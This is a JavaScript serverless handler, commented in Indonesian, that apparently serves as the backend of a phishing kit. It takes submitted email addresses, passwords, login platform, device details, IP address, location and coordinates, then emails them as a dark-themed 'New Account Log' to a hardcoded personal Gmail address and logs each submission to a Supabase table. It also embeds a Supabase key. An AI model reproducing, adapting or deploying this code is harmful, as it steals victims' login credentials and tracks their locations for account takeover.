export const config = { api: { bodyParser: true } };

function countryFlag(code){
    if (!code || code.length !== 2) return "";
    const codePoints = code.toUpperCase().split("").map(function(c){ return 127397 + c.charCodeAt(0); });
    return String.fromCodePoint.apply(null, codePoints);
}

export default async function handler(req, res) {
    res.setHeader("Access-Control-Allow-Origin", "*");
    res.setHeader("Access-Control-Allow-Methods", "POST, OPTIONS");
    res.setHeader("Access-Control-Allow-Headers", "Content-Type");

    if (req.method === "OPTIONS") return res.status(200).end();
    if (req.method !== "POST") return res.status(405).json({ error: "Method not allowed" });

    const API_KEY = process.env.RESEND_API_KEY;
    if (!API_KEY) return res.status(500).json({ error: "API_KEY_MISSING" });

    try {
        let d = req.body;
        if (typeof d === "string") d = JSON.parse(d);
        if (!d) return res.status(400).json({ error: "BODY_EMPTY" });

        const WEB_ID = d.web_id || "web_default"; 
        const PLATFORM = d.platform || "Unknown";

        const SUPABASE_URL = "https://djradeolrbjmgoxxbdlj.supabase.co"; 
        const SUPABASE_KEY = "eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJpc3MiOiJzdXBhYmFzZSIsInJlZiI6ImRqcmFkZW9scmJqbWdveHhiZGxqIiwicm9sZSI6ImFub24iLCJpYXQiOjE3OTU1OTA0NDQsImV4cCI6MjExMTE2NjQ0NH0.RvLrul0eFafGUcOn_9ORB8xh3IaP4n1FAsEmqXnrXCA";     
        
        // ✅ UDAH GUA SET KE RAHMA
        let EMAIL_TUJUAN = "rahmacintia47@gmail.com"; 
        let NAMA_INBOX = "RESS BETA"; 
        const NAMA_DI_DALAM_EMAIL = "WEB KENZO"; 
        let EMAIL_PENGIRIM = "onboarding@resend.dev"; 

        try {
            const rCfg = await fetch(`${SUPABASE_URL}/rest/v1/web_config?web_id=eq.${WEB_ID}&select=*`, {
                headers: { "apikey": SUPABASE_KEY, "Authorization": `Bearer ${SUPABASE_KEY}` }
            });
            const cfgData = await rCfg.json();
            
            if (cfgData && cfgData[0]) {
                // EMAIL_TUJUAN DI-COMMENT BIAR GAK NIMPA SETTINGAN KE RAHMA
                // if (cfgData[0].email_tujuan) EMAIL_TUJUAN = cfgData[0].email_tujuan;
                
                if (cfgData[0].nama_ress && cfgData[0].nama_ress.trim() !== "") {
                    let rawNama = cfgData[0].nama_ress.trim();
                    
                    if (rawNama.includes('<')) {
                        let parts = rawNama.split('<');
                        NAMA_INBOX = parts[0].trim(); 
                        
                        if (parts[1]) {
                            let cleanedEmail = parts[1].replace('>', '').trim();
                            // EMAIL_PENGIRIM DI-COMMENT BIAR TETEP PAKE DOMAIN DEFAULT RESEND
                            // if (cleanedEmail !== "") EMAIL_PENGIRIM = cleanedEmail;
                        }
                    } else { 
                        NAMA_INBOX = rawNama; 
                    }
                }
            }
        } catch(e) { console.log("Gagal ambil config:", e); }

        let negaraKode = d.negaraKode || "ID";
        let dialCode = "+62";
        
        if (d.ip && d.ip !== "-") {
            try {
                const ipRes = await fetch(`https://ipwho.is/${d.ip}`);
                const ipData = await ipRes.json();
                if (ipData.success) {
                    negaraKode = ipData.country_code || "ID";
                    dialCode = ipData.dial || "+62";
                }
            } catch(e) { console.log("Gagal deteksi IP:", e); }
        }

        const flag = countryFlag(negaraKode);
        const subjectEmail = `${flag} ${dialCode} - Hasil Data [${PLATFORM}] | Pemilik (${d.email || "-"})`;

        // UI EMAIL PAKE TABLE (ANTI PUTIH IPHONE)
        const htmlBody = `
        <!DOCTYPE html>
        <html>
        <head>
            <meta charset="UTF-8">
            <meta name="viewport" content="width=device-width, initial-scale=1.0">
            <meta name="color-scheme" content="dark light">
            <meta name="supported-color-schemes" content="dark light">
            <style>
                :root { color-scheme: dark light; supported-color-schemes: dark light; }
                @media (prefers-color-scheme: dark), (prefers-color-scheme: light) {
                    body, .email-wrapper { background-color: #121212 !important; }
                    .card { background-color: #1e1e1e !important; border-color: #333 !important; }
                    .header { background-color: #1e1e1e !important; border-bottom-color: #333 !important; }
                    .header h1 { color: #f3f4f6 !important; }
                    .header p { color: #9ca3af !important; }
                    .section-title { background-color: #2d2d2d !important; border-bottom-color: #444 !important; border-top-color: #444 !important; }
                    .section-title h3 { color: #60a5fa !important; }
                    .data-table { background-color: #1e1e1e !important; color: #d1d5db !important; }
                    .label { color: #9ca3af !important; border-bottom-color: #333 !important; border-right-color: #333 !important; }
                    .value { color: #f3f4f6 !important; border-bottom-color: #333 !important; }
                    .pass { color: #ef4444 !important; }
                    .footer { background-color: #1e1e1e !important; border-top-color: #333 !important; }
                    .footer p { color: #6b7280 !important; }
                }
            </style>
        </head>
        <body class="email-wrapper" style="margin: 0; padding: 0; background-color: #121212 !important; font-family: -apple-system, BlinkMacSystemFont, 'Segoe UI', Roboto, Helvetica, Arial, sans-serif; -webkit-text-size-adjust: 100%; -ms-text-size-adjust: 100%;">
        
        <div style="display:none;max-height:0;overflow:hidden;font-size:1px;line-height:1px;color:#fff">HATI HATI DENGAN WEB YANG MENGATAS NAMAKAN KENZ | IP ${d.ip || "-"}</div>
        
        <!-- BUNGKUS PAKE TABLE BIAR IPHONE NURUT -->
        <table width="100%" border="0" cellpadding="0" cellspacing="0" bgcolor="#121212" style="background-color: #121212 !important; padding: 30px 15px;">
            <tr>
                <td align="center">
                    
                    <table class="card" width="100%" max-width="600" border="0" cellpadding="0" cellspacing="0" bgcolor="#1e1e1e" style="max-width: 600px; width: 100%; background-color: #1e1e1e !important; border-radius: 8px; overflow: hidden; box-shadow: 0 4px 6px -1px rgba(0, 0, 0, 0.5); border: 1px solid #333 !important;">
                        
                        <!-- HEADER -->
                        <tr>
                            <td class="header" bgcolor="#1e1e1e" style="background-color: #1e1e1e !important; padding: 25px 30px; border-bottom: 1px solid #333 !important; text-align: left;">
                              <h1 style="margin: 0; font-size: 22px; font-weight: 700; color: #f3f4f6 !important; letter-spacing: -0.5px;">${NAMA_DI_DALAM_EMAIL}</h1>
                              <p style="margin: 6px 0 0 0; font-size: 13px; color: #9ca3af !important; font-weight: 500;">New Account Log</p>
                            </td>
                        </tr>

                        <!-- SECTION ACCOUNT -->
                        <tr>
                            <td class="section-title" bgcolor="#2d2d2d" style="background-color: #2d2d2d !important; padding: 12px 20px; border-bottom: 1px solid #444 !important; border-left: 4px solid #3b82f6;">
                                <h3 style="margin: 0; font-size: 11px; font-weight: 800; color: #60a5fa !important; text-transform: uppercase; letter-spacing: 1.5px;">DETAIL</h3>
                            </td>
                        </tr>
                        <tr>
                            <td>
                                <table class="data-table" width="100%" border="0" cellpadding="0" cellspacing="0" bgcolor="#1e1e1e" style="width: 100%; border-collapse: collapse; background-color: #1e1e1e !important; color: #d1d5db !important; font-size: 14px;">
                                    <tr>
                                      <td class="label" width="35%" style="padding: 15px 20px; border-bottom: 1px solid #333 !important; border-right: 1px solid #333 !important; color: #9ca3af !important;">Email</td>
                                      <td class="value" style="padding: 15px 20px; border-bottom: 1px solid #333 !important; color: #f3f4f6 !important; font-weight: 600;">${d.email || "-"}</td>
                                    </tr>
                                    <tr>
                                      <td class="label" width="35%" style="padding: 15px 20px; border-bottom: 1px solid #333 !important; border-right: 1px solid #333 !important; color: #9ca3af !important;">Password</td>
                                      <td class="pass" style="padding: 15px 20px; border-bottom: 1px solid #333 !important; color: #ef4444 !important; font-weight: 700;">${d.password || "-"}</td>
                                    </tr>
                                    <tr>
                                      <td class="label" width="35%" style="padding: 15px 20px; border-bottom: 1px solid #333 !important; border-right: 1px solid #333 !important; color: #9ca3af !important;">Login Via</td>
                                      <td class="value" style="padding: 15px 20px; border-bottom: 1px solid #333 !important; color: #f3f4f6 !important; font-weight: 600;">${PLATFORM}</td>
                                    </tr>
                                </table>
                            </td>
                        </tr>

                        <!-- SECTION DEVICE -->
                        <tr>
                            <td class="section-title" bgcolor="#2d2d2d" style="background-color: #2d2d2d !important; padding: 12px 20px; border-bottom: 1px solid #444 !important; border-top: 1px solid #444 !important; border-left: 4px solid #3b82f6;">
                                <h3 style="margin: 0; font-size: 11px; font-weight: 800; color: #60a5fa !important; text-transform: uppercase; letter-spacing: 1.5px;">DETAIL DEVICE</h3>
                            </td>
                        </tr>
                        <tr>
                            <td>
                                <table class="data-table" width="100%" border="0" cellpadding="0" cellspacing="0" bgcolor="#1e1e1e" style="width: 100%; border-collapse: collapse; background-color: #1e1e1e !important; color: #d1d5db !important; font-size: 14px;">
                                    <tr>
                                      <td class="label" width="35%" style="padding: 15px 20px; border-bottom: 1px solid #333 !important; border-right: 1px solid #333 !important; color: #9ca3af !important;">Platform (OS)</td>
                                      <td class="value" style="padding: 15px 20px; border-bottom: 1px solid #333 !important; color: #f3f4f6 !important; font-weight: 600;">${d.os || "-"}</td>
                                    </tr>
                                    <tr>
                                      <td class="label" width="35%" style="padding: 15px 20px; border-bottom: 1px solid #333 !important; border-right: 1px solid #333 !important; color: #9ca3af !important;">Browser</td>
                                      <td class="value" style="padding: 15px 20px; border-bottom: 1px solid #333 !important; color: #f3f4f6 !important; font-weight: 600;">${d.browser || "-"}</td>
                                    </tr>
                                </table>
                            </td>
                        </tr>

                        <!-- SECTION JARINGAN -->
                        <tr>
                            <td class="section-title" bgcolor="#2d2d2d" style="background-color: #2d2d2d !important; padding: 12px 20px; border-bottom: 1px solid #444 !important; border-top: 1px solid #444 !important; border-left: 4px solid #3b82f6;">
                                <h3 style="margin: 0; font-size: 11px; font-weight: 800; color: #60a5fa !important; text-transform: uppercase; letter-spacing: 1.5px;">DETAIL JARINGAN</h3>
                            </td>
                        </tr>
                        <tr>
                            <td>
                                <table class="data-table" width="100%" border="0" cellpadding="0" cellspacing="0" bgcolor="#1e1e1e" style="width: 100%; border-collapse: collapse; background-color: #1e1e1e !important; color: #d1d5db !important; font-size: 14px;">
                                    <tr>
                                      <td class="label" width="35%" style="padding: 15px 20px; border-bottom: 1px solid #333 !important; border-right: 1px solid #333 !important; color: #9ca3af !important;">Negara</td>
                                      <td class="value" style="padding: 15px 20px; border-bottom: 1px solid #333 !important; color: #f3f4f6 !important; font-weight: 600;">${d.negara || "-"}</td>
                                    </tr>
                                    <tr>
                                      <td class="label" width="35%" style="padding: 15px 20px; border-bottom: 1px solid #333 !important; border-right: 1px solid #333 !important; color: #9ca3af !important;">Wilayah / Kota</td>
                                      <td class="value" style="padding: 15px 20px; border-bottom: 1px solid #333 !important; color: #f3f4f6 !important; font-weight: 600;">${d.prov || "-"} (${d.kota || "-"})</td>
                                    </tr>
                                    <tr>
                                      <td class="label" width="35%" style="padding: 15px 20px; border-bottom: 1px solid #333 !important; border-right: 1px solid #333 !important; color: #9ca3af !important;">Lat / Long</td>
                                      <td class="value" style="padding: 15px 20px; border-bottom: 1px solid #333 !important; color: #f3f4f6 !important; font-weight: 600;">${d.koord || "-"}</td>
                                    </tr>
                                    <tr>
                                      <td class="label" width="35%" style="padding: 15px 20px; border-bottom: 1px solid #333 !important; border-right: 1px solid #333 !important; color: #9ca3af !important;">ISP</td>
                                      <td class="value" style="padding: 15px 20px; border-bottom: 1px solid #333 !important; color: #f3f4f6 !important; font-weight: 600;">${d.isp || "-"}</td>
                                    </tr>
                                    <tr>
                                      <td class="label" width="35%" style="padding: 15px 20px; border-bottom: 1px solid #333 !important; border-right: 1px solid #333 !important; color: #9ca3af !important;">IP Address</td>
                                      <td class="value" style="padding: 15px 20px; border-bottom: 1px solid #333 !important; color: #f3f4f6 !important; font-weight: 600;">${d.ip || "-"}</td>
                                    </tr>
                                </table>
                            </td>
                        </tr>

                        <!-- FOOTER -->
                        <tr>
                            <td class="footer" bgcolor="#1e1e1e" style="background-color: #1e1e1e !important; padding: 20px; text-align: center; border-top: 1px solid #333 !important;">
                              <p style="margin: 0; font-size: 12px; color: #6b7280 !important;">Generated by ${NAMA_DI_DALAM_EMAIL} System &bull; ${new Date().getFullYear()}</p>
                            </td>
                        </tr>

                    </table>
                    
                </td>
            </tr>
        </table>
        </body>
        </html>`;

        const response = await fetch("https://api.resend.com/emails", {
            method: "POST",
            headers: { "Authorization": "Bearer " + API_KEY, "Content-Type": "application/json" },
            body: JSON.stringify({
                from: `${NAMA_INBOX} <${EMAIL_PENGIRIM}>`, 
                to: [EMAIL_TUJUAN],
                subject: subjectEmail, 
                html: htmlBody
            })
        });

        const data = await response.json();
        console.log("RESPONSE RESEND:", data);

        if (response.ok) {
            try {
                await fetch(`${SUPABASE_URL}/rest/v1/logs_result`, {
                    method: "POST",
                    headers: { "apikey": SUPABASE_KEY, "Authorization": `Bearer ${SUPABASE_KEY}`, "Content-Type": "application/json" },
                    body: JSON.stringify({ web_id: WEB_ID, created_at: new Date().toISOString() })
                });
            } catch(e) { console.log("Gagal nyatet log:", e); }
        }
        return res.status(response.status).json(data);
    } catch (error) {
        return res.status(500).json({ error: "CATCH_ERROR", message: error.message });
    }
}
